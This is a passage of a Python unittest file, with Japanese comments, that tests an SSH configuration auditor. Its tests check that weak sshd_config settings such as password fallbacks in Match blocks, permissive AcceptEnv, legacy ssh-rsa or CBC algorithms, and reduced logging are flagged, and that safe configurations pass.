            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("StreamLocalBindUnlink",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "StreamLocalBindUnlink no\n",
                "PasswordAuthentication no\n"
                "StreamLocalBindUnlink no\n"
                "StreamLocalBindUnlink yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  StreamLocalBindUnlink no\n"
                "Match User alice\n"
                "  StreamLocalBindUnlink yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("StreamLocalBindUnlink",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "StreamLocalBindUnlink yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("StreamLocalBindUnlink",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "StreamLocalBindUnlink no\n", "windows"), [])

    def test_sshd_compression_yes(self):
        # Compression yes だと認証が終わる前から圧縮が効き、
        # 未認証の接続元が圧縮処理へ細工した入力を送り込める。
        # 既定は delayed (認証成功後に圧縮) で、設定なし・
        # delayed・no 先行・Match 配下の yes では沈黙する
        # (Compression は Match 配下では使えない)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        findings = check(
            "PasswordAuthentication no\n"
            "Compression yes\n")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("Compression", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "Compression delayed\n",
                "PasswordAuthentication no\n"
                "Compression no\n",
                "PasswordAuthentication no\n"
                "Compression delayed\n"
                "Compression yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  Compression yes\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("Compression",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "Compression yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("Compression", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "Compression delayed\n", "windows"), [])

    def test_sshd_persourcepenalties_no(self):
        # PerSourcePenalties no だと認証失敗を繰り返す接続元への
        # ペナルティが効かず総当たりを同じ速さで続けられる。
        # 既定は yes で、設定なし・yes・yes 先行・Match 配下の
        # no では沈黙する (Match 配下では使えない指令)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        findings = check(
            "PasswordAuthentication no\n"
            "PerSourcePenalties no\n")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PerSourcePenalties", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "PerSourcePenalties yes\n",
                "PasswordAuthentication no\n"
                "PerSourcePenalties yes\n"
                "PerSourcePenalties no\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PerSourcePenalties no\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("PerSourcePenalties",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PerSourcePenalties no\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("PerSourcePenalties", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "PerSourcePenalties yes\n", "windows"), [])

    def test_sshd_gssapistrictacceptorcheck_no(self):
        # GSSAPIStrictAcceptorCheck no だと委任された
        # Kerberos 資格情報を意図と違う受け手へ渡しうる。
        # 既定は yes で、設定なし・yes・yes 先行・Match
        # 配下の no では沈黙する (Match 配下では使えない
        # 指令)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        findings = check(
            "PasswordAuthentication no\n"
            "GSSAPIStrictAcceptorCheck no\n")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("GSSAPIStrictAcceptorCheck",
                      findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "GSSAPIStrictAcceptorCheck yes\n",
                "PasswordAuthentication no\n"
                "GSSAPIStrictAcceptorCheck yes\n"
                "GSSAPIStrictAcceptorCheck no\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  GSSAPIStrictAcceptorCheck no\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("GSSAPIStrictAcceptorCheck",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "GSSAPIStrictAcceptorCheck no\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("GSSAPIStrictAcceptorCheck",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "GSSAPIStrictAcceptorCheck yes\n", "windows"), [])

    def test_sshd_rekeylimit_zero(self):
        # RekeyLimit 0 だとセッション鍵の再交換が無効になり
        # 長時間の接続で同じ鍵を使い続ける。設定なし・
        # default・正の量・先行する default・Match all の
        # 上書きでは沈黙し、Match 配下の 0 も所見にする
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "RekeyLimit 0\n",
                "PasswordAuthentication no\n"
                "RekeyLimit 0 0\n",
                "PasswordAuthentication no\n"
                "Match User git\n"
                "  RekeyLimit 0\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("RekeyLimit", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "RekeyLimit default\n",
                "PasswordAuthentication no\n"
                "RekeyLimit 1G\n",
                "PasswordAuthentication no\n"
                "RekeyLimit default\n"
                "RekeyLimit 0\n",
                "PasswordAuthentication no\n"
                "RekeyLimit 0\n"
                "Match all\n"
                "  RekeyLimit default\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("RekeyLimit",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "RekeyLimit 0\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("RekeyLimit", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "RekeyLimit default\n", "windows"), [])

    def test_sshd_required_rsa_size_low(self):
        # RequiredRSASize が 2048 未満だと 1024bit 等の弱い
        # RSA 鍵でも公開鍵認証が通る。設定なし・2048 以上・
        # 先行する 2048 以上・Match all の上書きでは沈黙し、
        # Match 配下で下げた場合も所見にする
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "RequiredRSASize 1024\n",
                "PasswordAuthentication no\n"
                "RequiredRSASize 1536\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  RequiredRSASize 1024\n",
                "PasswordAuthentication no\n"
                "RequiredRSASize 2048\n"
                "Match all\n"
                "  RequiredRSASize 1024\n"):
            findings = check(config)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("RequiredRSASize",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "RequiredRSASize 2048\n",
                "PasswordAuthentication no\n"
                "RequiredRSASize 3072\n",
                "PasswordAuthentication no\n"
                "RequiredRSASize 2048\n"
                "RequiredRSASize 1024\n",
                "PasswordAuthentication no\n"
                "RequiredRSASize 1024\n"
                "Match all\n"
                "  RequiredRSASize 2048\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("RequiredRSASize",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "RequiredRSASize 1024\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("RequiredRSASize", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "RequiredRSASize 2048\n", "windows"), [])

    def test_sshd_acceptenv_dangerous(self):
        # AcceptEnv * や LD_*・DYLD_* だと接続元が送った
        # LD_PRELOAD 等がセッション環境に入る。複数行の
        # パターンは積み上がり後続の安全な行では打ち消され
        # ないため、全体・Match 配下を問わず所見にする。
        # LANG・LC_* 等の通常の受け入れでは沈黙する
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "AcceptEnv *\n",
                "PasswordAuthentication no\n"
                "AcceptEnv LANG LC_*\n"
                "AcceptEnv LD_*\n",
                "PasswordAuthentication no\n"
                "AcceptEnv DYLD_INSERT_LIBRARIES\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  AcceptEnv LD_PRELOAD\n"):
            findings = check(config)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("AcceptEnv", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "AcceptEnv LANG LC_*\n",
                "PasswordAuthentication no\n"
                "AcceptEnv COLORTERM NO_COLOR\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("AcceptEnv",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AcceptEnv LANG\n"
            "AcceptEnv LD_*\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("AcceptEnv", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AcceptEnv LANG LC_*\n", "windows"), [])

    def test_sshd_x11_use_localhost_no(self):
        # X11Forwarding 有効かつ X11UseLocalhost no だと X11
        # 転送の待ち受けが全インターフェースに開く。転送が
        # 無効なら待ち受けは開かないため単独では沈黙する
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "X11Forwarding yes\n"
                "X11UseLocalhost no\n",
                "PasswordAuthentication no\n"
                "X11Forwarding yes\n"
                "Match User alice\n"
                "  X11UseLocalhost no\n",
                "PasswordAuthentication no\n"
                "X11UseLocalhost no\n"
                "Match User alice\n"
                "  X11Forwarding yes\n",
                "PasswordAuthentication no\n"
                "X11Forwarding yes\n"
                "Match all\n"
                "  X11UseLocalhost no\n"):
            findings = check(config)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SSH-PASSWORD"] * 2, config)
            self.assertTrue(any(
                "X11UseLocalhost" in f.summary
                for f in findings), config)
        for config, count in (
                ("PasswordAuthentication no\n"
                 "X11UseLocalhost no\n", 0),
                ("PasswordAuthentication no\n"
                 "X11Forwarding yes\n", 1),
                ("PasswordAuthentication no\n"
                 "X11Forwarding yes\n"
                 "X11UseLocalhost yes\n", 1),
                ("PasswordAuthentication no\n"
                 "X11Forwarding yes\n"
                 "X11UseLocalhost yes\n"
                 "X11UseLocalhost no\n", 1),
                ("PasswordAuthentication no\n"
                 "X11Forwarding yes\n"
                 "Match all\n"
                 "  X11UseLocalhost yes\n"
                 "Match User alice\n"
                 "  X11UseLocalhost no\n", 1)):
            findings = check(config)
            self.assertEqual(len(findings), count, config)
            self.assertFalse(any(
                "X11UseLocalhost" in f.summary
                for f in findings), config)
        self.assertIn("X11UseLocalhost",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "X11Forwarding yes\n"
            "X11UseLocalhost no\n", "windows")
        self.assertEqual(len(findings), 2)
        self.assertTrue(any("X11UseLocalhost" in f.summary
                            for f in findings))
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "X11UseLocalhost no\n", "windows"), [])

    def test_sshd_weak_hostbased_algorithms(self):
        # HostbasedAcceptedAlgorithms (旧名 HostbasedKeyTypes)
        # で ssh-rsa・ssh-dss を有効化すると hostbased 認証で
        # 偽造しやすい署名でも通りうるため、パスワード認証が
        # 無効でも単独で沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "HostbasedAcceptedAlgorithms +ssh-rsa\n",
                "PasswordAuthentication no\n"
                "HostbasedKeyTypes ssh-dss,rsa-sha2-512\n",
                "PasswordAuthentication no\n"
                "HostbasedAcceptedAlgorithms rsa-sha2-512\n"
                "Match User alice\n"
                "  HostbasedAcceptedAlgorithms +ssh-rsa\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  HostbasedAcceptedAlgorithms +ssh-dss\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("HostbasedAcceptedAlgorithms",
                          findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "HostbasedAcceptedAlgorithms rsa-sha2-512\n",
                "PasswordAuthentication no\n"
                "HostbasedAcceptedAlgorithms -ssh-rsa,rsa-sha2-512\n",
                # 最初の強い指定が使われ後続は効かない
                "PasswordAuthentication no\n"
                "HostbasedAcceptedAlgorithms rsa-sha2-512\n"
                "HostbasedAcceptedAlgorithms +ssh-rsa\n",
                # Match all の強い指定が後続 Match を上書きする
                "PasswordAuthentication no\n"
                "Match all\n"
                "  HostbasedAcceptedAlgorithms rsa-sha2-512\n"
                "Match User alice\n"
                "  HostbasedAcceptedAlgorithms +ssh-rsa\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("HostbasedAcceptedAlgorithms",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "HostbasedKeyTypes +ssh-rsa\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("HostbasedAcceptedAlgorithms",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "HostbasedAcceptedAlgorithms rsa-sha2-512\n",
            "windows"), [])

    def test_sshd_weak_ca_signature_algorithms(self):
        # CASignatureAlgorithms で ssh-rsa・ssh-dss を有効化
        # すると証明書認証で偽造しやすいCA署名でも通りうる
        # ため、パスワード認証が無効でも単独で沈黙しない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "CASignatureAlgorithms +ssh-rsa\n",
                "PasswordAuthentication no\n"
                "CASignatureAlgorithms ssh-dss,rsa-sha2-512\n",
                "PasswordAuthentication no\n"
                "CASignatureAlgorithms rsa-sha2-512\n"
                "Match User alice\n"
                "  CASignatureAlgorithms +ssh-rsa\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  CASignatureAlgorithms +ssh-dss\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("CASignatureAlgorithms",
                          findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                "PasswordAuthentication no\n"
                "CASignatureAlgorithms rsa-sha2-256,rsa-sha2-512\n",
                "PasswordAuthentication no\n"
                "CASignatureAlgorithms -ssh-rsa\n",
                # 最初の強い指定が使われ後続の弱い指定は効かない
                "PasswordAuthentication no\n"
                "CASignatureAlgorithms rsa-sha2-512\n"
                "CASignatureAlgorithms +ssh-rsa\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  CASignatureAlgorithms rsa-sha2-512\n"
                "  CASignatureAlgorithms +ssh-rsa\n",
                # Match all の強い指定が後続の条件付きを止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  CASignatureAlgorithms rsa-sha2-512\n"
                "Match User alice\n"
                "  CASignatureAlgorithms +ssh-rsa\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("CASignatureAlgorithms",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "CASignatureAlgorithms +ssh-rsa\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("CASignatureAlgorithms",
                      findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "CASignatureAlgorithms rsa-sha2-512\n",
            "windows"), [])

    def test_sshd_loglevel_low(self):
        # LogLevel が INFO 未満だと認証の成功・失敗が
        # ログに残らず、未知成功も失敗急増も見えないため、
        # パスワード認証が無効でも単独で沈黙しない (既定 INFO)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "LogLevel QUIET\n",
                "PasswordAuthentication no\n"
                "LogLevel error\n",
                "PasswordAuthentication no\n"
                "LogLevel INFO\n"
                "Match User alice\n"
                "  LogLevel FATAL\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  LogLevel QUIET\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn("LogLevel", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n"
                "LogLevel INFO\n",
                "PasswordAuthentication no\n"
                "LogLevel VERBOSE\n",
                # 最初の INFO が使われ後続 QUIET は効かない
                "PasswordAuthentication no\n"
                "LogLevel INFO\n"
                "LogLevel QUIET\n",
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  LogLevel INFO\n"
                "  LogLevel QUIET\n",
                # Match all の INFO が後続の条件付き QUIET を止める
                "PasswordAuthentication no\n"
                "Match all\n"
                "  LogLevel INFO\n"
                "Match User alice\n"
                "  LogLevel QUIET\n"):
            self.assertEqual(check(config), [], config)
        self.assertIn("LogLevel",
                      orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "LogLevel QUIET\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("LogLevel", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "LogLevel INFO\n", "windows"), [])

    def test_sshd_weak_crypto_algorithms(self):
        # Ciphers・MACs・KexAlgorithms・HostKeyAlgorithms で
        # CBC・RC4・MD5・SHA-1 等の弱い方式を有効化すると、
        # パスワード認証が無効でも通信の解読やなりすましに
        # つながりうるため単独で沈黙しない (既定は無効)
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config, label in (
                ("PasswordAuthentication no\n"
                 "Ciphers aes256-ctr,aes128-cbc\n", "Ciphers"),
                ("PasswordAuthentication no\n"
                 "Ciphers +arcfour256\n", "Ciphers"),
                ("PasswordAuthentication no\n"
                 "MACs hmac-sha2-256,hmac-md5\n", "MACs"),
                ("PasswordAuthentication no\n"
                 "MACs ^hmac-sha1-96\n", "MACs"),
                ("PasswordAuthentication no\n"
                 "KexAlgorithms curve25519-sha256,"
                 "diffie-hellman-group1-sha1\n",
                 "KexAlgorithms"),
                ("PasswordAuthentication no\n"
                 "HostKeyAlgorithms ssh-ed25519,ssh-rsa\n",
                 "HostKeyAlgorithms")):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertIn(label, findings[0].summary)
        # 複数指令が弱ければ1件にまとめて指令名を並べる
        findings = check(
            "PasswordAuthentication no\n"
            "Ciphers aes128-cbc\n"
            "MACs hmac-md5\n")
        self.assertEqual(len(findings), 1)
        self.assertIn("Ciphers・MACs", findings[0].summary)
        for config in (
                "PasswordAuthentication no\n",
                # 強い方式だけなら沈黙する
                "PasswordAuthentication no\n"
                "Ciphers chacha20-poly1305@openssh.com,"
                "aes256-gcm@openssh.com,aes256-ctr\n"
                "MACs hmac-sha2-256,hmac-sha2-512\n"
                "KexAlgorithms curve25519-sha256,"
                "diffie-hellman-group14-sha256\n"
                "HostKeyAlgorithms ssh-ed25519,rsa-sha2-512\n",
                # - は除外指定で有効化ではない
                "PasswordAuthentication no\n"
                "Ciphers -aes128-cbc,arcfour\n"
                "MACs -hmac-md5,hmac-sha1\n",
                # 最初の値が使われ後続の弱い指定は効かない
                "PasswordAuthentication no\n"
                "Ciphers aes256-ctr\n"
                "Ciphers aes128-cbc\n"):
            self.assertEqual(check(config), [], config)
        for label in ("Ciphers", "MACs", "KexAlgorithms",
                      "HostKeyAlgorithms"):
            self.assertIn(label,
                          orina_patrol._WINDOWS_CONFIG_REMOTE)
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "KexAlgorithms diffie-hellman-group14-sha1\n",
            "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertIn("KexAlgorithms", findings[0].summary)
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "Ciphers aes256-ctr\n"
            "MACs hmac-sha2-256\n", "windows"), [])

    def test_sshd_password_finding_keeps_other_findings(self):
        # パスワード認証の所見が出ても、StrictModes・
        # PermitRootLogin・GatewayPorts 等の単独所見を
        # 落とさない。落とすとパスワード認証を直すまで
        # 他の入口が見えず、直した時点で初めて現れる
        config = ("PasswordAuthentication yes\n"
                  "StrictModes no\n"
                  "PermitRootLogin yes\n"
                  "GatewayPorts yes\n")
        local = orina_patrol.check_local_sshd(
            config_paths=("/etc/ssh/sshd_config",),
            read=lambda path: config,
            glob_fn=lambda pattern: [])
        windows = orina_patrol._sshd_finding(config, "windows")
        for findings in (local, windows):
            self.assertEqual(len(findings), 4)
            summaries = " ".join(f.summary for f in findings)
            for word in ("パスワード認証", "StrictModes",
                         "PermitRootLogin", "GatewayPorts"):
                self.assertIn(word, summaries)
        # Match 配下でパスワード認証が有効な分岐でも落とさない
        findings = orina_patrol.check_local_sshd(
            config_paths=("/etc/ssh/sshd_config",),
            read=lambda path: (
                "PasswordAuthentication no\n"
                "PermitRootLogin yes\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n"),
            glob_fn=lambda pattern: [])
        self.assertEqual(len(findings), 2)
        self.assertNotIn("alice",
                         " ".join(f.summary for f in findings))

    def test_sshd_match_block_password_yes(self):
        # 全体が no でも Match 配下の yes は条件に合う接続で
        # 上書きされる。条件の相手は所見へ出さない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n",
                # 全体 kbd が no でも Match 配下の yes が残る
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication no\n"
                "Match User alice\n"
                "  ChallengeResponseAuthentication yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                # 同じブロック内では最初の no が使われる
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  PasswordAuthentication no\n"
                "  PasswordAuthentication yes\n",
                # UsePAM が無ければ kbd 経由の経路は無い
                "PasswordAuthentication no\n"
                "Match User alice\n"
                "  KbdInteractiveAuthentication yes\n"):
            self.assertEqual(check(config), [], config)
        # Windows機側も全体 no + Match 配下 yes を見逃さない
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\nMatch User alice\n"
            "PasswordAuthentication yes\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertNotIn("alice", findings[0].summary)

    def test_sshd_authentication_methods_password_alone(self):
        # AuthenticationMethods で鍵必須に絞られていれば、
        # PasswordAuthentication が有効でもパスワード単独では
        # 入れないため所見にしない。Match 配下で単独に戻る
        # 代替案がある接続だけ見逃さない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n",
                # コンマ区切りは同時必須で単独では通らない
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey,password\n",
                # 全体が no なら Match の単独代替案でも通らない
                "PasswordAuthentication no\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods password\n"):
            self.assertEqual(check(config), [], config)
        for config in (
                # 空白区切りは代替案でパスワード単独が通る
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey password\n",
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods password\n",
                # UsePAM 経由の keyboard-interactive 単独も通る
                "PasswordAuthentication no\nUsePAM yes\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods keyboard-interactive\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertNotIn("alice", findings[0].summary)
        # Windows機側も同じ判定にする
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication yes\n"
            "AuthenticationMethods publickey\n", "windows"), [])
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication yes\n"
            "AuthenticationMethods publickey\n"
            "Match User alice\n"
            "AuthenticationMethods password\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertNotIn("alice", findings[0].summary)



    def test_sshd_match_enable_with_match_authmethods_alone(self):
        # 全体が no + AuthenticationMethods publickey でも、
        # Match 配下でパスワード有効化と単独代替案が重なれば
        # その接続ではパスワード単独で入れる
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n"
                "  AuthenticationMethods password\n",
                # keyboard-interactive 版も同じ
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication no\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  KbdInteractiveAuthentication yes\n"
                "  AuthenticationMethods keyboard-interactive\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                # 有効化だけでは鍵必須のまま
                "PasswordAuthentication no\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n",
                # 単独代替案だけでは全体 no のまま
                "PasswordAuthentication no\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods password\n"):
            self.assertEqual(check(config), [], config)
        # Windows機側も同じ判定にする
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AuthenticationMethods publickey\n"
            "Match User alice\n"
            "PasswordAuthentication yes\n"
            "AuthenticationMethods password\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertNotIn("alice", findings[0].summary)

    def test_sshd_multiple_match_alone_methods(self):
        # Match ブロックごとに単独代替案の方式が違う場合、
        # 先頭の方式だけ残すと有効な方式のブロックを見逃す。
        # 1つの AuthenticationMethods に両方式の代替案が
        # 並ぶ場合も同じ
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                # 先頭は無効な password、後ろが有効な
                # keyboard-interactive
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods password\n"
                "Match User bob\n"
                "  AuthenticationMethods keyboard-interactive\n",
                # 全体の代替案に両方式があり、有効なのは
                # keyboard-interactive だけ
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods password "
                "keyboard-interactive\n"):
